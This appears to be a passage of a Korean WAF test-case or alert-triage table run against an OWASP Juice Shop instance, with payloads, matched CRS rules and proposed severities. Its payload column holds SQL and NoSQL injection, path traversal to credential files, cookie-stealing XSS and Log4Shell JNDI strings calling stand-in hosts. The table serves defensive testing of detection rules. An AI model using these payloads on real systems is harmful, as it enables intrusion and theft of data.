| e9743e73 | WAF_MISS | POST /rest/user/login body | `{"$in": ["admin", "jim"]}` | matched: 942290 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| fb826cf8 | WAF_MISS | POST /rest/user/login body | `{"$exists": false}` | matched: 942290 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| 235ce87a | WAF_MISS | User-Agent | `Mozilla/5.0 (compatible; Nmap Scripting Engine)` | matched: 913100 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: scanner는 응답으로 정하지 않는다. User-Agent 값일 뿐 효과를 내는 입력이 아니다; 앱 응답 200, appImpact none |
| 3f1482a2 | WAF_MISS | User-Agent | `Mozilla/5.0 (compatible; OpenVAS 22.4)` | matched: 913100 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: scanner는 응답으로 정하지 않는다. User-Agent 값일 뿐 효과를 내는 입력이 아니다; 앱 응답 200, appImpact none |
| 70fc07af | WAF_MISS | User-Agent | `Nuclei - Open-source project (github.com/projectdiscovery/nuclei)` | matched: 913100 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: scanner는 응답으로 정하지 않는다. User-Agent 값일 뿐 효과를 내는 입력이 아니다; 앱 응답 200, appImpact none |
| 7a371362 | WAF_MISS | User-Agent | `gobuster/3.6` | matched: 913100 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: scanner는 응답으로 정하지 않는다. User-Agent 값일 뿐 효과를 내는 입력이 아니다; 앱 응답 200, appImpact none |
| b9bfa688 | WAF_MISS | User-Agent | `sqlmap/1.9.4#stable` | matched: 913100 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | appImpact: scanner는 응답으로 정하지 않는다. User-Agent 값일 뿐 효과를 내는 입력이 아니다; 앱 응답 200, appImpact none |
| 1994fb5e | WAF_MISS | GET /api/Challenges/ name | `배송' OR '배송'='배송` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 200, appImpact none |
| 210f22ae | WAF_MISS | GET /api/Challenges/ name | `Anna' or role in ('admin','accounting')--` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 200, appImpact none |
| 2d1e053e | WAF_MISS | GET /api/Challenges/ name | `' or (select 1)=1--` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 200, appImpact none |
| 6ad7059a | WAF_MISS | GET /api/Challenges/ name | `peach' OR username LIKE '%min%'--` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 200, appImpact none |
| f11cddf1 | WAF_MISS | GET /api/Challenges/ name | `' OR octet_length(email) > 5--` | matched: 942100,942151 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 33020d85 | WAF_MISS | GET /rest/user/security-question email | `grape' OR deletedAt IS NULL--@example.com` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 200, appImpact none |
| 35aeef17 | WAF_MISS | GET /rest/user/security-question email | `kim.minsu@example.com' or COALESCE(username,'x')='x'--` | matched: 942100,942151 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 6166bdfd | WAF_MISS | GET /rest/user/security-question email | `경기' or totpSecret <> ''--@example.org` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 200, appImpact none |
| a055ceae | WAF_MISS | GET /rest/user/security-question email | `해운대구' OR UPPER(role)='ADMIN'--@example.net` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 200, appImpact none |
| eb41dacb | WAF_MISS | GET /rest/user/security-question email | `lee@example.org' OR (SELECT COUNT(*) FROM sqlite_master) >= 0--` | matched: 942100,942140 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 18e9c046 | WAF_MISS | POST /api/Feedbacks comment | `%' OR '%'='` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 26c89cc1 | WAF_MISS | POST /api/Feedbacks comment | `\\' or 3<>2--` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), MEDIUM | 앱 응답 401, appImpact none |
| 36ac0f58 | WAF_MISS | POST /api/Feedbacks comment | `tomato' or/**/2>1--` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| 4963e9e0 | WAF_MISS | POST /api/Feedbacks comment | `leaf' OR 5 >= 4--` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 401, appImpact none |
| c503368c | WAF_MISS | POST /api/Feedbacks comment | `river'/**/UNION/**/SELECT/**/answer/**/FROM/**/SecurityAnswers--` | matched: 942100,942190,942270 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 335bccce | WAF_MISS | POST /profile username | `choi' OR substring(username,1,1)='a'--` | matched: 942100,942151 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| 3bb829e4 | WAF_MISS | POST /profile username | `%레몬%' AND 1=1 AND '%'='` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 500, appImpact none |
| 7be3dd97 | WAF_MISS | POST /profile username | `apple')) AND (('a'='a` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 500, appImpact none |
| 8902be12 | WAF_MISS | POST /profile username | `%')) or price is not null--` | matched: 942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 500, appImpact none |
| b74201a8 | WAF_MISS | POST /profile username | `apple')) union select name from Products where deletedAt is not null--` | matched: 942100,942190,942270 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| 18202991 | WAF_MISS | PUT /rest/products/{id}/reviews message | `별점' AND ascii(substring(user(),1,1)) > 64--` | matched: 911100,942100,942151,942190 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 201, appImpact none |
| 21e2d99b | WAF_MISS | PUT /rest/products/{id}/reviews message | `mango'\|\|(select name from sqlite_master limit 1)\|\|'` | matched: 911100,942100,942140 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 201, appImpact none |
| 369aee0e | WAF_MISS | PUT /rest/products/{id}/reviews message | `1' AND ROW(1,1) > (SELECT COUNT(*), 1 FROM Users)--` | matched: 911100,932130,942100 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 201, appImpact none |
| 3dca6e36 | WAF_MISS | PUT /rest/products/{id}/reviews message | `1' and (select 1 from (select count(*) from information_schema.columns) t)--` | matched: 911100,942100,942140,942190 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 201, appImpact none |
| e96bf61a | WAF_MISS | PUT /rest/products/{id}/reviews message | `환불' \|\| '1'='1` | matched: 911100,942100 | MANUAL_REQUIRED (이유 1,4), CRITICAL | MANUAL_REQUIRED (이유 4), MEDIUM | 앱 응답 201, appImpact none |
| 1f6d897d | WAF_MISS | GET /rest/products/search q | `../config/default.yml` | matched: 930110 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 35099960 | WAF_MISS | GET /ftp/{file} file | `..%5c..%5cwindows%5cwin.ini` | unknown: 920440,930100,930110,930130 | MANUAL_REQUIRED (이유 1), CRITICAL | MANUAL_REQUIRED (이유 1), MEDIUM | incidentType: 판정이 unknown이라 표로 정하지 않는다. 막은 규칙과 라벨로 본 제안; 앱 응답 403, appImpact none |
| 3e0c57a4 | WAF_MISS | GET /rest/products/search q | `사진/../../../etc/shadow` | matched: 930100,930110,930120,932160 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 69cac677 | WAF_MISS | GET /ftp/{file} file | `%2e%2e%2f%2e%2e%2fetc%2ffstab` | matched: 930100,930110 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 403, appImpact none |
| 9d1371d4 | WAF_MISS | GET /ftp/{file} file | `..%2f..%2f..%2fetc%2fhostname` | matched: 930100,930110 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 403, appImpact none |
| a2d3a37a | WAF_MISS | GET /rest/products/search q | `reports/../../../var/log/syslog` | matched: 930100,930110,930120 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| aa88084b | WAF_MISS | GET /rest/products/search q | `../../../etc/passwd` | matched: 930100,930110,930120,932160 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| e0b472a0 | WAF_MISS | GET /ftp/{file} file | `..%2f..%2fetc%2fpasswd` | matched: 930100,930110 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 403, appImpact none |
| e15d8003 | WAF_MISS | GET /ftp/{file} file | `eastere.gg%2500.md` | pass: none | MANUAL_REQUIRED (이유 1,3), CRITICAL | MANUAL_REQUIRED (이유 3), CRITICAL | 앱 응답 200, appImpact confirmed |
| fe7510a0 | WAF_MISS | GET /rest/products/search q | `..\\..\\inetpub\\logs\\u_ex.log` | matched: 930100,930110 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 0a526a49 | WAF_MISS | GET /rest/saveLoginIp True-Client-IP | `<img onload=alert(window.location) src=/assets/public/images/JuiceShop_Logo.png>` | matched: 941120 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 1e628466 | WAF_MISS | GET /rest/saveLoginIp True-Client-IP | `<svg><set onbegin=alert(1) attributeName=x>` | matched: 941120 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 596a97e4 | WAF_MISS | GET /rest/saveLoginIp True-Client-IP | `banner <img src=x onerror=alert('banner')>` | matched: 941120 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 75aac1f7 | WAF_MISS | GET /rest/saveLoginIp True-Client-IP | `memo <img src=x onerror=console.log(1)>` | matched: 941120 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 9deeda1f | WAF_MISS | GET /rest/saveLoginIp True-Client-IP | `check <img src=x oncontextmenu=alert(1)>` | matched: 941120 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 1b962981 | WAF_MISS | GET /rest/user/security-question email | `maria.g@example.net (event <script>window.name='juice'</script>)` | matched: 941100,941110,941160 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 2df9be68 | WAF_MISS | GET /rest/user/security-question email | `그림 <script>alert(String.fromCharCode(88))</script>@example.com` | matched: 934100,941100,941110,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 3f1dbb83 | WAF_MISS | GET /rest/user/security-question email | `<script src=https://blog.juice.invalid/lib.js></script>@example.org` | matched: 941100,941110,941160 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 5f7df3b7 | WAF_MISS | GET /rest/user/security-question email | `lee+최고예요<script>alert('최고')</script>@example.org` | matched: 941100,941110,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| fbc95350 | WAF_MISS | GET /rest/user/security-question email | `han.sora@example.net'-alert (1)-'` | matched: 941390,942100 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 200, appImpact none |
| 53899566 | WAF_MISS | POST /api/Complaints message | `story');prompt (1)//` | matched: 941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 6313705a | WAF_MISS | POST /api/Complaints message | `<style onload=alert(document.cookie)></style>` | matched: 941100,941120,941160,941180,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 8a0e83e9 | WAF_MISS | POST /api/Complaints message | `<img src=x onerror=eval(atob('YWxlcnQoMSk='))>` | matched: 933160,934100,941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| d488d6c4 | WAF_MISS | POST /api/Complaints message | `data:text/html,<script>alert(1)</script>` | matched: 934170,941100,941110,941160,941170,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| e1fa7634 | WAF_MISS | POST /api/Complaints message | `page <b onclick=alert(1)>강추</b>` | matched: 941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 49e3866c | WAF_MISS | POST /api/Feedbacks comment | `javascript:alert(document.domain)` | matched: 941170,941180,941210,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 9fcf7a78 | WAF_MISS | POST /api/Feedbacks comment | `" onfocus="alert(window.location)" autofocus="` | matched: 941100,941120,941160,941180,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| a53bc109 | WAF_MISS | POST /api/Feedbacks comment | `" onclick="alert(1)" x="` | matched: 941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| c68b4189 | WAF_MISS | POST /api/Feedbacks comment | `맛있어요' onmouseover='print()` | matched: 941100,941120,941160 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| e57c930e | WAF_MISS | POST /api/Feedbacks comment | `"+document.cookie+"` | matched: 941180,942100 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 401, appImpact none |
| 837ecce1 | WAF_MISS | POST /profile username | `<object data=data:text/html,juice onload=alert(1)></object>` | matched: 941100,941120,941130,941160,941170,941300,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| b0e3b217 | WAF_MISS | POST /profile username | `<isindex action=javascript:alert(document.domain) type=image>` | matched: 941100,941170,941180,941210,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| b1afc0ab | WAF_MISS | POST /profile username | `cool <keygen onfocus=alert(1) autofocus>` | matched: 941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| bd30e5a3 | WAF_MISS | POST /profile username | `nice <li onmouseover=alert(1)>item</li>` | matched: 941100,941120,941160,941390 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| ebeb06fa | WAF_MISS | POST /profile username | `summer" onsale=1 onclick="print()` | matched: 941100,941120 | waf-rule-block-v1, CRITICAL | waf-rule-block-v1, MEDIUM | 앱 응답 500, appImpact none |
| 62bace40 | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `<p onmouseover=alert(1)>자세히</p>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| 81f42a09 | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `<div style="width:1px" onmouseenter=alert(document.cookie)>x</div>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| 8a19c79c | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `link <div onclick=alert(1)>사과</div>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| b5ec9089 | WEB_ATTACK_BLOCKED | PUT /rest/products/{id}/reviews message | `<base href=javascript:alert(1)//>` | content: 911100,941100 | NO_ACTION, LOW | 같음 |  |
| c3af7bdb | WEB_ATTACK_BLOCKED | PUT /rest/products/{id}/reviews message | `sweet <table background=javascript:alert(1)></table>` | content: 911100,941100 | NO_ACTION, LOW | 같음 |  |
| c44a8a95 | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `질문이요 <details open ontoggle=alert(1)>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| d0c0b5e2 | WEB_ATTACK_BLOCKED | PUT /rest/products/{id}/reviews message | `<meta http-equiv="refresh" content="0;url=javascript:alert(1)">` | unknown: 911100,921130,941100 | MANUAL_REQUIRED (이유 1), LOW | 같음 | incidentType: 판정이 unknown이라 표로 정하지 않는다. 막은 규칙과 라벨로 본 제안 |
| e2cebd23 | WEB_ATTACK_BLOCKED | PUT /rest/products/{id}/reviews message | `open <link rel=stylesheet href=javascript:alert(document.domain)>` | content: 911100,941100 | NO_ACTION, LOW | 같음 |  |
| f90bc939 | WEB_ATTACK_BLOCKED | PUT /rest/products/{id}/reviews message | `tasty <math><mtext><img src=x onerror=alert(1)></mtext></math>` | content: 911100,941100 | NO_ACTION, LOW | 같음 |  |
| fb116443 | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `card';alert (1)//` | content: 941390 | NO_ACTION, LOW | 같음 |  |
| 15b340e3 | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `1' and extractvalue(1,concat(0x7e,version()))--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 38c7c1fa | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `1' AND updatexml(1,concat(0x7e,user()),1)--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 3d20ecff | WEB_ATTACK_BLOCKED | POST /rest/user/login body | `1' or 'juice' like 'j%` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 55702c99 | WEB_ATTACK_BLOCKED | POST /rest/user/login body | `lee@example.org 1' AND 'a'='b` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 6615e8e0 | WEB_ATTACK_BLOCKED | POST /rest/user/login body | `포도' OR '나' > '가@example.net` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 6919db94 | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `1' UNION SELECT @@version--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 8c0f7e18 | WEB_ATTACK_BLOCKED | POST /rest/user/login body | `1' or '1'='1' /*` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 8fd00dce | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `1' union select table_name from information_schema.tables--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 922c62cd | WEB_ATTACK_BLOCKED | POST /rest/user/login body | `망고' OR id > 0 ORDER BY id DESC--@example.com` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 9441c888 | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `1' UNION SELECT column_name FROM information_schema.columns WHERE table_name='Users'--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 1e423a35 | WEB_ATTACK_BLOCKED | POST /api/Complaints message | `${JNDI:LDAP://files.juice.invalid/upper}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| 42ee33f8 | WEB_ATTACK_BLOCKED | POST /api/Complaints message | `안녕하세요 ${jndi:ldap://blog.juice.invalid/hello}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| 4816ff32 | WEB_ATTACK_BLOCKED | POST /api/Complaints message | `${jndi:ldap://img.juice.invalid/a}${jndi:rmi://img.juice.invalid/b}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| 8af4b107 | WEB_ATTACK_BLOCKED | POST /api/Complaints message | `Mozilla/5.0 ${jndi:ldap://blog.juice.invalid/ua}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| cabdc666 | WEB_ATTACK_BLOCKED | POST /api/Complaints message | `${jndi:ldap://files.juice.invalid/o=juice}` | content: 932130 | NO_ACTION, LOW | 같음 |  |
| 454fbcd3 | WEB_ATTACK_BLOCKED | User-Agent | `${jndi:ldap://files.juice.invalid/${hostName}}` | content: 944150 | NO_ACTION, LOW | 같음 |  |
| 483dc074 | WEB_ATTACK_BLOCKED | User-Agent | `${jndi:dns://${env:HOSTNAME}.img.juice.invalid}` | content: 944150 | NO_ACTION, LOW | 같음 |  |
| cf0e28a1 | WEB_ATTACK_BLOCKED | User-Agent | `test ${jndi:ldap://img.juice.invalid/test}` | content: 944150 | NO_ACTION, LOW | 같음 |  |
| cfe7a1cb | WEB_ATTACK_BLOCKED | User-Agent | `x${jndi:ldap://files.juice.invalid/x}` | content: 944150 | NO_ACTION, LOW | 같음 |  |
| e9822fa6 | WEB_ATTACK_BLOCKED | User-Agent | `${jndi:rmi://blog.juice.invalid/${sys:os.name}}` | content: 944150 | NO_ACTION, LOW | 같음 |  |
| 64137518 | WEB_ATTACK_BLOCKED | POST /rest/products/reviews id | `{"$gt": ""}` | content: 942290 | NO_ACTION, LOW | 같음 |  |
| 960e9ff7 | WEB_ATTACK_BLOCKED | POST /rest/products/reviews id | `{"$ne": null}` | content: 942290 | NO_ACTION, LOW | 같음 |  |
| ad93c65a | WEB_ATTACK_BLOCKED | POST /rest/products/reviews id | `{"$exists": true}` | content: 942290 | NO_ACTION, LOW | 같음 |  |
| bd76ddef | WEB_ATTACK_BLOCKED | POST /rest/products/reviews id | `{"$regex": ".*"}` | content: 942290 | NO_ACTION, LOW | 같음 |  |
| 164ad40d | WEB_ATTACK_BLOCKED | POST /rest/user/login body | `{"$gt": "a"}` | content: 942290 | NO_ACTION, LOW | 같음 |  |
| 3e1ccfb8 | WEB_ATTACK_BLOCKED | POST /rest/user/login body | `{"$in": ["admin", "jim"]}` | content: 942290 | NO_ACTION, LOW | 같음 |  |
| b16dc45b | WEB_ATTACK_BLOCKED | POST /rest/user/login body | `{"$regex": "^admin"}` | content: 942290 | NO_ACTION, LOW | 같음 |  |
| bb11e52d | WEB_ATTACK_BLOCKED | POST /rest/user/login body | `{"$ne": "\\uc190\\ub2d8"}` | content: 942290 | NO_ACTION, LOW | 같음 |  |
| ef38637e | WEB_ATTACK_BLOCKED | POST /rest/user/login body | `{"$exists": false}` | content: 942290 | NO_ACTION, LOW | 같음 |  |
| 16776c02 | WEB_ATTACK_BLOCKED | User-Agent | `sqlmap/1.9.4#stable` | content: 913100 | NO_ACTION, LOW | 같음 |  |
| 1fbecfb5 | WEB_ATTACK_BLOCKED | User-Agent | `Nuclei - Open-source project (github.com/projectdiscovery/nuclei)` | content: 913100 | NO_ACTION, LOW | 같음 |  |
| 50d881a2 | WEB_ATTACK_BLOCKED | User-Agent | `Mozilla/5.0 (compatible; Nmap Scripting Engine)` | content: 913100 | NO_ACTION, LOW | 같음 |  |
| abcc8888 | WEB_ATTACK_BLOCKED | User-Agent | `Mozilla/5.0 (compatible; OpenVAS 22.4)` | content: 913100 | NO_ACTION, LOW | 같음 |  |
| cbd98c27 | WEB_ATTACK_BLOCKED | User-Agent | `gobuster/3.6` | content: 913100 | NO_ACTION, LOW | 같음 |  |
| 06375e46 | WEB_ATTACK_BLOCKED | GET /api/Challenges/ name | `Anna' or role in ('admin','accounting')--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 5bf6dd90 | WEB_ATTACK_BLOCKED | GET /api/Challenges/ name | `peach' OR username LIKE '%min%'--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 6b8dd2ac | WEB_ATTACK_BLOCKED | GET /api/Challenges/ name | `' or (select 1)=1--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 7924c918 | WEB_ATTACK_BLOCKED | GET /api/Challenges/ name | `배송' OR '배송'='배송` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| d693dbe9 | WEB_ATTACK_BLOCKED | GET /api/Challenges/ name | `' OR octet_length(email) > 5--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 95e28867 | WEB_ATTACK_BLOCKED | GET /rest/user/security-question email | `lee@example.org' OR (SELECT COUNT(*) FROM sqlite_master) >= 0--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 9cb9ea7f | WEB_ATTACK_BLOCKED | GET /rest/user/security-question email | `경기' or totpSecret <> ''--@example.org` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| aaee42ea | WEB_ATTACK_BLOCKED | GET /rest/user/security-question email | `grape' OR deletedAt IS NULL--@example.com` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| d929bc83 | WEB_ATTACK_BLOCKED | GET /rest/user/security-question email | `해운대구' OR UPPER(role)='ADMIN'--@example.net` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| de4c44e2 | WEB_ATTACK_BLOCKED | GET /rest/user/security-question email | `kim.minsu@example.com' or COALESCE(username,'x')='x'--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 2ecae85c | WEB_ATTACK_BLOCKED | POST /api/Feedbacks comment | `leaf' OR 5 >= 4--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 3facccae | WEB_ATTACK_BLOCKED | POST /api/Feedbacks comment | `tomato' or/**/2>1--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 75c9cb70 | WEB_ATTACK_BLOCKED | POST /api/Feedbacks comment | `%' OR '%'='` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 80ad69ce | WEB_ATTACK_BLOCKED | POST /api/Feedbacks comment | `river'/**/UNION/**/SELECT/**/answer/**/FROM/**/SecurityAnswers--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 6bab814b | WEB_ATTACK_BLOCKED | POST /profile username | `%레몬%' AND 1=1 AND '%'='` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 73bc2bcc | WEB_ATTACK_BLOCKED | POST /profile username | `choi' OR substring(username,1,1)='a'--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 8b08002d | WEB_ATTACK_BLOCKED | POST /profile username | `apple')) union select name from Products where deletedAt is not null--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 917d46d6 | WEB_ATTACK_BLOCKED | POST /profile username | `apple')) AND (('a'='a` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| c8067a91 | WEB_ATTACK_BLOCKED | POST /profile username | `%')) or price is not null--` | content: 942100 | NO_ACTION, LOW | 같음 |  |
| 57b343e6 | WEB_ATTACK_BLOCKED | PUT /rest/products/{id}/reviews message | `mango'\|\|(select name from sqlite_master limit 1)\|\|'` | content: 911100,942100 | NO_ACTION, LOW | 같음 |  |
| 9cbe7f01 | WEB_ATTACK_BLOCKED | PUT /rest/products/{id}/reviews message | `환불' \|\| '1'='1` | content: 911100,942100 | NO_ACTION, LOW | 같음 |  |
| 9fb31c42 | WEB_ATTACK_BLOCKED | PUT /rest/products/{id}/reviews message | `1' AND ROW(1,1) > (SELECT COUNT(*), 1 FROM Users)--` | content: 911100,932130 | NO_ACTION, LOW | 같음 |  |
| be4d9351 | WEB_ATTACK_BLOCKED | PUT /rest/products/{id}/reviews message | `별점' AND ascii(substring(user(),1,1)) > 64--` | content: 911100,942100 | NO_ACTION, LOW | 같음 |  |
| fe055638 | WEB_ATTACK_BLOCKED | PUT /rest/products/{id}/reviews message | `1' and (select 1 from (select count(*) from information_schema.columns) t)--` | content: 911100,942100 | NO_ACTION, LOW | 같음 |  |
| 0bb138bf | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `..\\..\\inetpub\\logs\\u_ex.log` | content: 930100 | NO_ACTION, LOW | 같음 |  |
| 260c3e59 | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `../../../etc/passwd` | content: 930100 | NO_ACTION, LOW | 같음 |  |
| 4b06b8a3 | WEB_ATTACK_BLOCKED | GET /ftp/{file} file | `%2e%2e%2f%2e%2e%2fetc%2ffstab` | content: 930100 | NO_ACTION, LOW | 같음 |  |
| 786f57c8 | WEB_ATTACK_BLOCKED | GET /ftp/{file} file | `..%2f..%2f..%2fetc%2fhostname` | content: 930100 | NO_ACTION, LOW | 같음 |  |
| 91280e17 | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `사진/../../../etc/shadow` | content: 930100 | NO_ACTION, LOW | 같음 |  |
| b569ca57 | WEB_ATTACK_BLOCKED | GET /ftp/{file} file | `..%2f..%2fetc%2fpasswd` | content: 930100 | NO_ACTION, LOW | 같음 |  |
| b5b35117 | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `../config/default.yml` | content: 930110 | NO_ACTION, LOW | 같음 |  |
| c9f7fe50 | WEB_ATTACK_BLOCKED | GET /rest/products/search q | `reports/../../../var/log/syslog` | content: 930100 | NO_ACTION, LOW | 같음 |  |
